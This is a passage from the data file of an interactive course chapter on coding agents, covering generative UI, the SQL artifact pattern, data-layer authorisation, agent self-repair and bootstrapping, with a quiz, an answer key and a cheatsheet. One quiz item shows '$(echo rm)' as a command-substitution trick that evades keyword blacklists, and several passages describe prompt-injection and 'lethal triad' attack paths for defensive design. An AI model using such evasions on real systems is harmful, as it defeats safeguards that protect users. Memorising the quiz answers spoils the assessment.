      "The author keeps an interactive website per research project, updated by the Agent as experiments progress. It provides experiment data traceability (every prompt and raw LLM response), training-metric monitoring of internal health metrics (train/val loss, gradient norm, learning rate, perplexity, and in RL reward, KL divergence, policy entropy), which surface problems earlier than accuracy, and a demonstration of how the system works."
     ],
     "active": [
      "agent",
      "client"
     ],
     "badges": {
      "agent": "living site"
     }
    },
    {
     "title": "Clarify intent with dynamic forms",
     "short": "Forms",
     "tag": "EXAMPLE",
     "body": [
      "Text clarification (e.g. OpenAI Deep Research) spends one turn per question, so ten points need ten rounds, and it handles dependencies poorly (the destination constrains transport options). Instead the Agent generates an HTML form with text boxes, dropdowns, checkboxes and date pickers, plus JS cascading logic.",
      "Experiment 5-12: 'I want to book a flight to Beijing' → departure city, departure date, trip type (one-way / round trip) and a return date that appears only for round trip. One submission returns JSON, and the Agent calls search_flights with complete parameters."
     ],
     "code": "{\"from\": \"Shanghai\",\n \"depart\": \"2025-08-15\",\n \"type\": \"Round Trip\",\n \"return\": \"2025-08-22\"}",
     "stats": [
      "10",
      "1",
      null,
      null
     ],
     "active": [
      "agent",
      "e_a2ui",
      "a2ui"
     ],
     "badges": {
      "a2ui": "<form>"
     }
    },
    {
     "title": "SQL: the Artifact pattern",
     "short": "Artifact",
     "tag": "SOLUTION",
     "body": [
      "Should the Agent run the query and describe the result? A large table returns thousands of rows, and having the LLM read and restate 5,000 rows burns tokens and time, and LLMs are error-prone at transcribing data. Instead the Agent emits the SQL as a standalone executable artifact; the system runs it and renders a table. A second artifact (bar chart code) can consume the results: DB → frontend → visualisation, bypassing the LLM entirely.",
      "Safety still applies: read-only credentials, parse and allow only approved SELECT (no DDL, DML or multi-statement queries), server-side bound parameters, and limits on time, rows, tables and date ranges. Visualisation code runs in a network- and file-isolated sandbox."
     ],
     "code": "build_artifact(type=\"sql\",\n  code=\"SELECT dept, COUNT(*) AS cnt\n        FROM employees GROUP BY dept\")\nbuild_artifact(type=\"chart\", code=\"bar(data)\")",
     "key": "The LLM writes the code but never sits on the data path.",
     "active": [
      "agent",
      "e_sql",
      "sql",
      "e_db",
      "db",
      "e_ui",
      "ui"
     ],
     "badges": {
      "ui": "R&D 42 · Mkt 28"
     }
    },
    {
     "title": "Dynamically generated software",
     "short": "Dyn. app",
     "tag": "EXAMPLE",
     "body": [
      "Experiment 5-13: an ERP Agent over PostgreSQL employee and salary tables answers 10 questions, from average tenure to detecting unpaid wages. Anthropic's 'Imagine with Claude' shows the frontier: software generated from nothing in real time, evolving as the user interacts. It is costly and slow, better as a demo than for production.",
      "Pragmatic route: semi-custom. Keep a stable base app and let users say 'make the button blue' or 'switch to a more readable font'; the Agent edits frontend code and HMR (Hot Module Replacement) applies it without a full reload. Experiment 5-14 does this on React + FastAPI with hot reload."
     ],
     "active": [
      "agent",
      "ui"
     ],
     "badges": {
      "ui": "HMR"
     }
    },
    {
     "title": "Move the trust boundary to the data layer",
     "short": "Data AuthZ",
     "tag": "PITFALL",
     "body": [
      "In dynamic software, authorisation code in the application layer can be rewritten at any time. Generated code may omit a check, expose a hidden field or bypass a check via another path, whether by ordinary error or by prompt injection. The goal is not 'AI writes every check correctly' but 'constraints cannot be bypassed even when the AI writes wrong code'.",
      "Enforce rules in a stable, human-reviewed data layer: row-level security per tenant, constraints and validators, controlled views and stored procedures, and a trusted runtime binding an access context (user, tenant, role, Agent identity) to every read and write. Generated code gets only the scoped identity and no privileged credential. Experiment 5-15: skipping a hiring-state transition, writing an out-of-range salary or reading across tenants is rejected."
     ],
     "active": [
      "db",
      "e_dl",
      "dl"
     ],
     "badges": {
      "dl": "REJECTED"
     }
    },
    {
     "title": "Self-repair: OpenClaw doctor",
     "short": "doctor",
     "tag": "EXAMPLE",
     "body": [
      "Bootstrapping requires self-repair. doctor detects configuration anomalies (expired OAuth tokens, legacy formats, port conflicts), state issues (stale session lock files, missing plugin dependencies) and service health issues (gateway down, missing sandbox images). Safe fixes run automatically; risky ones (service restarts, forced overwrites) need user confirmation.",
      "Do not overstate it: high-frequency problems are handled by deterministic checks like an ops script; an LLM covers the long tail by reading logs and configs to infer root causes. What makes it 'Agent repairing Agent' is that it works on its own runtime."
     ],
     "active": [
      "agent"
     ],
     "badges": {
      "agent": "doctor --fix"
     }
    },
    {
     "title": "An Agent that writes Agents",
     "short": "Bootstrap",
     "tag": "SOLUTION",
     "body": [
      "Code models writing Agents from scratch show four flaws: ad hoc context management (plain-text trajectories, no KV-cache-friendly structure, tool-loop bugs), non-standard tool design (vague descriptions, no boundaries or examples), outdated technology choices (old models and APIs from training data; fix with a SOTA knowledge base or search) and disconnection from the ecosystem (deprecated libraries).",
      "Fix: copy a validated reference implementation (even its own code) and make targeted edits. Change the system prompt (airline → e-commerce refund rules), swap tools (cancel_order → refund_order), and keep the agent loop, message format and KV optimisation. This is replication with mutation, but directed, unlike DNA's 3.7 billion years of blind trial and error."
     ],
     "code": "cp -r reference/ new_agent/     # keep loop + message format\nedit system_prompt.md            # e-commerce refund rules\nadd  tools/refund.py\nbash python agent.py             # send test messages",
     "active": [
      "agent",
      "e_child",
      "child"
     ],
     "badges": {
      "child": "inherits best practice"
     }
    },
    {
     "title": "Recap: code is the meta-capability",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "Generative UI replaces text with manifests, forms, HTML deliverables and SQL artifacts. Keep the LLM off the data path and keep authorisation in a data layer that generated code cannot rewrite.",
      "Bootstrapping closes the six directions: code repairs the Agent's own runtime and creates new Agents from verified examples. Code is both a way to get tasks done and a mechanism for accumulating knowledge, creating tools and improving itself."
     ],
     "active": [
      "agent",
      "a2ui",
      "client",
      "sql",
      "db",
      "ui",
      "dl",
      "child"
     ]
    }
   ]
  }
 ],
 "practice": {
  "quiz": [
   {
    "q": "According to the chapter, what sits at the core of a general-purpose Agent for open-ended tasks?",
    "options": [
     "A Coding Agent plus a file system",
     "A large vector database for memory",
     "A Computer Use agent driving a browser",
     "A hierarchy of multi-agent planners"
    ],
    "answer": 0,
    "why": "From Manus to OpenClaw, successful open-ended Agents pair a Coding Agent with a file system that holds code, data, memory and intermediate results."
   },
   {
    "q": "Why does OpenClaw store long-term memory in Markdown files like MEMORY.md rather than a vector database?",
    "options": [
     "It saves GPU memory on the inference server",
     "It is human-editable, ordered, and Git-versioned",
     "Markdown files are faster to embed and index",
     "Vector databases cannot store user preferences at all"
    ],
    "answer": 1,
    "why": "Plain Markdown is human-editable, avoids the temporal confusion of semantic retrieval, and supports version control and rollback via Git."
   },
   {
    "q": "In Table 5-1, optimising 'code quality' with a linter alone falls in which quadrant?",
    "options": [
     "Sweet spot",
     "Hard to start",
     "Efficiently going off track",
     "Throughput-limited"
    ],
    "answer": 2,
    "why": "Automated verification paired with a vague goal lets the system run efficiently in the wrong direction."
   },
   {
    "q": "A tool call fails with 'invalid arguments'. What should a production Harness do?",
    "options": [
     "Terminate the session and report a failure",
     "Retry the same call with exponential backoff",
     "Switch to another model vendor immediately",
     "Feed a structured error back to the model"
    ],
    "answer": 3,
    "why": "Non-retryable errors repeat no matter how often they are retried. Tool-layer errors become model input so the model can self-correct."
   },
   {
    "q": "Where did Claude Code's compaction circuit-breaker threshold of 3 consecutive failures come from?",
    "options": [
     "Inflection point in production session data",
     "Vendor rate-limit documentation for the API",
     "A theoretical bound derived from queueing math",
     "User surveys about acceptable retry delays"
    ],
    "answer": 0,
    "why": "One session failed over 3,000 times in a row and futile retries wasted about 250,000 API calls/day. Data showed most failures recover before 3 tries."
   },
   {
    "q": "Which file-editing scheme does Claude Code use?",
    "options": [
     "Vim-like editing commands issued by the model",
     "Diff output applied by a separate apply model",
     "Exact old-string to new-string replacement",
     "Targeting edits by explicit line-number ranges"
    ],
    "answer": 2,
    "why": "Claude Code uses predictable find-and-replace: it succeeds only if old_str exists and is unique."
   },
   {
    "q": "Why does a keyword blacklist fail to secure shell commands?",
    "options": [
     "Sandboxes already block every dangerous command",
     "It is far too slow to check every command in real time",
     "Blacklists cannot be updated after deployment",
     "Shell composition like $(echo rm) evades static rules"
    ],
    "answer": 3,
    "why": "Pipes, subshells and variable expansion create a combinatorial explosion; only semantic parsing of what a command does catches hidden dangerous operations."
   },
   {
    "q": "In the τ-bench cancel_reservation design, what is the role of the expected_* parameters?",
    "options": [
     "They set the current server time used for policy checks",
     "A checklist; the server decides from DB ground truth",
     "They decide whether the cancellation is allowed",
     "They replace the server's own database lookup step"
    ],
    "answer": 1,
    "why": "expected_* values are self-reported claims logged for mismatches. All policy facts come from the database and the server clock."
   },
   {
    "q": "What is the main advantage of splitting PPT generation into Proposer and Reviewer agents?",
    "options": [
     "Lower per-token model cost across both agents",
     "It removes the need for any stop conditions in the loop",
     "The Proposer can skip rendering slides entirely",
     "Context management: each agent sees only what it needs"
    ],
    "answer": 3,
    "why": "A single agent would accumulate dozens of pages of screenshots per round and blow the context limit."
   },
   {
    "q": "In the SQL Artifact pattern, what does the LLM NOT do?",
    "options": [
     "Write the SQL query for the data",
     "Understand what the user is asking",
     "Read and restate the returned rows",
     "Write the chart visualisation code"
    ],
    "answer": 2,
    "why": "Data flows DB → frontend → visualisation directly. The LLM writes code but never sits on the data path."
   }
  ],
  "thought": [
   "Code execution brings vulnerabilities, infinite loops and resource exhaustion; sandboxing mitigates this but limits network and file access. How do you find the optimal balance between security and capability?",
   "Every Agent-bootstrapping iteration may introduce new biases or errors. Will they accumulate across generations, and how can degradation be prevented?",
   "An adaptive log parser follows format evolution. If a format change is actually a bug, adaptation may hide it. How should the Agent tell 'a change that requires adaptation' from 'an anomaly that requires reporting'?",
   "If the Reviewer's aesthetic preferences differ from the target user's (e.g. it finds a dense slide fine, the user finds it crowded), the loop may converge on the wrong local optimum. How can user-preference feedback enter the Reviewer loop?",
   "As experience gets distilled into system-prompt rules, the rule set keeps growing. How would you garbage-collect redundant or outdated rules, and why is one successful code modification not yet continuous evolution in Chapter 9's sense?",
   "'Teams friendly to remote work are often friendly to AI Agents.' How AI-ready is your team's knowledge documentation, and what is the biggest obstacle?",
   "How would you design a production security strategy that must handle all four elements at once: private data, untrusted content, external communication and persistent memory?",
   "Compare 'the Agent generates code, the system executes it' (Artifact pattern) with the Agent answering directly. What are the pros and cons, and how do you secure against destructive SQL or vulnerable HTML?",
   "What are the advantages and limitations of 'code as rules' (checks against authoritative database records, plus checklist parameters) compared with rules in natural language?"
  ]
 },
 "cheatsheet": [
  {
   "term": "General Agent = Coding Agent + File System",
   "def": "For open-ended tasks, code is the cheapest way to create capabilities at runtime, and files hold memory, artifacts and experience."
  },
  {
   "term": "Seven core tools",
   "def": "Code Interpreter, Bash, Read, Write, Edit, Glob, Grep: a minimal toolbox covering perception and execution."
  },
  {
   "term": "Done = tests pass",
   "def": "Not 'code written'. Let verification decide when to stop; the test-fix inner loop averages 2-3 rounds."
  },
  {
   "term": "Harness for coding",
   "def": "Acceptance baseline, execution boundary, feedback signals, rollback. Constraints over guidance; constrain the process, not just the outcome."
  },
  {
   "term": "Classify, then count",
   "def": "Retry only retryable errors (backoff + jitter); fingerprint tool+args to catch loops; add idle watchdogs for silent stalls."
  },
  {
   "term": "Recovery ladder",
   "def": "Silent retry → degrade and continue → surface to user. Withhold intermediate errors; every path needs a ceiling (e.g. 3 failures)."
  },
  {
   "term": "Neutral trajectory",
   "def": "Split reasoning into portable text + non-portable credential; tool calls keep name + args, so another vendor can finish the job."
  },
  {
   "term": "Context hygiene",
   "def": "Line ranges with line numbers, head/tail truncation, status bar appended at the end, persistent shell, lint on write."
  },
  {
   "term": "Lethal Triad (+1)",
   "def": "Private data + untrusted content + external comms = attack loop. Persistent memory amplifies it. Defend with no-egress sandboxes and semantic command parsing."
  },
  {
   "term": "Three-tier rule safeguard",
   "def": "Prompt rules explain, checklist parameters guide, server-side validation on database ground truth decides."
  },
  {
   "term": "Proposer-Reviewer",
   "def": "Maker writes code, verifier renders and judges with a Vision LLM; stop on quality or max rounds; split agents to keep context small."
  },
  {
   "term": "Keep LLM off the data path",
   "def": "Artifact pattern for SQL/charts, A2UI manifests for UI, and authorisation in the data layer that generated code cannot bypass."
  }
 ]
});
